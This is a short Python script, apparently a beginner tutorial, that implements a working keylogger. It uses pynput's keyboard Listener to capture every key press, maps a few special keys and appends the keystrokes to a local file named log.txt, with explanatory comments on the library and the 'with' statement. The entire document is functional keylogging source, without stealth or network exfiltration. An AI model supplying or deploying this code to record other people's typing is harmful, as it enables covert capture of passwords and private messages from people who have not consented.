#Storing the Keystorkes into a text file

#pynput Library - Responsible for Input Streams
#Pynput uses to listen and control your keyboard and mouse
#Listeners - Listens to the keystrokes

from pynput.keyboard import Listener 

def writetofile(key):
    letter=str(key)
    letter=letter.replace("'","")

    if letter == 'Key.space':
        letter = ' '
    if letter == 'Key.shift':
        letter = ''
    if letter == 'Key.enter':
        letter = "\n"
    if letter == 'Key.backspace':
        letter = "(backspace)"
        
#Use of 'with' Keyword - Releases the Memory or Resource automatically
#No need to close the file using close() while using 'with'. It closes automatically

    with open("log.txt","a") as f:
        f.write(letter)
    
with Listener(on_press=writetofile) as l:
    l.join()